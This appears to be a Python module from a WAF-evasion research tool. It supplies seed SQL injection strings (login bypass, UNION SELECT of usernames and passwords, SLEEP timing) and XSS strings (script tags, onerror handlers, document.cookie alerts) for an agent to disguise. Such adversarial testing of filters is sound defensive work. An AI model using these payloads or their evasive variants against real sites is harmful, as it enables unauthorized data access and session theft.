"""
Seed payloads — the starting attacks the agent learns to disguise.

Each is a (payload, attack_type) pair. These are deliberately *textbook* attacks
(the kind in any security course); the agent's job is to find disguises that keep
them working while slipping past the WAF. Kept small and readable on purpose.
"""

from __future__ import annotations

SQLI_SEEDS = [
    "' OR 1=1 --",
    "' OR '1'='1",
    "1' UNION SELECT username, password FROM users --",
    "' OR 1=1 #",
    "admin' OR '1'='1' --",
    "1 UNION SELECT NULL, version() FROM users --",
    "' OR SLEEP(5) --",
    "1' AND 1=1 --",
]

XSS_SEEDS = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<body onload=alert(document.cookie)>",
    "<iframe src=javascript:alert(1)>",
    "javascript:alert(document.cookie)",
    '<a href="javascript:alert(1)">x</a>',
]

# (payload, attack_type) pairs
SEEDS: list[tuple[str, str]] = (
    [(p, "sqli") for p in SQLI_SEEDS] + [(p, "xss") for p in XSS_SEEDS]
)


def seeds_for(attack_types: list[str] | None = None) -> list[tuple[str, str]]:
    """Return seeds, optionally filtered to certain attack types."""
    if not attack_types:
        return list(SEEDS)
    return [(p, a) for (p, a) in SEEDS if a in attack_types]
